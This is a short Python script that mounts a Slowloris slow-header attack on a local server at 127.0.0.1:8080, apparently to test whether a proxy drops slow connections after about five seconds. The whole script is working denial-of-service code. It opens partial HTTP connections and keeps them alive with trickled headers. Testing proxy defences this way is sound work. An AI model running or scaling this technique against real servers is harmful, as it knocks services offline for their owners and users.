import socket
import time

TARGET_HOST = "127.0.0.1"
TARGET_PORT = 8080
SOCKET_COUNT = 15


def run_slowloris():
    sockets = []
    print(f"Launching Slowloris attack: opening {SOCKET_COUNT} partial HTTP connections...")

    for i in range(SOCKET_COUNT):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((TARGET_HOST, TARGET_PORT))
            s.sendall(b"GET / HTTP/1.1\r\nHost: api.autonlabs.co\r\nUser-Agent: Slowloris-Test\r\n")
            sockets.append((i + 1, s))
            print(f"[Socket #{i + 1}] Connected and sent partial headers")
        except Exception as e:
            print(f"[Socket #{i + 1}] Failed to connect: {e}")

    print("\nHolding sockets open and trickling headers every 2s (watch proxy drop at 5s)...")
    for tick in range(4):
        time.sleep(2)
        print(f"--- Tick {(tick + 1) * 2}s ---")
        for idx, s in list(sockets):
            closed = False
            try:
                s.sendall(f"X-Keep-Alive-{tick}: {tick}\r\n".encode("latin-1"))
                s.setblocking(False)
                try:
                    resp = s.recv(1024)
                    if resp:
                        first_line = resp.split(b"\r\n", 1)[0].decode("latin-1", errors="ignore")
                        print(f"[Socket #{idx}] Proxy defended -> {first_line}")
                        closed = True
                except BlockingIOError:
                    pass
                if not closed:
                    s.setblocking(True)
            except Exception:
                print(f"[Socket #{idx}] Closed by proxy")
                closed = True

            if closed:
                s.close()
                sockets.remove((idx, s))

    for _, s in sockets:
        s.close()
    print("Slowloris simulation complete.")


if __name__ == "__main__":
    run_slowloris()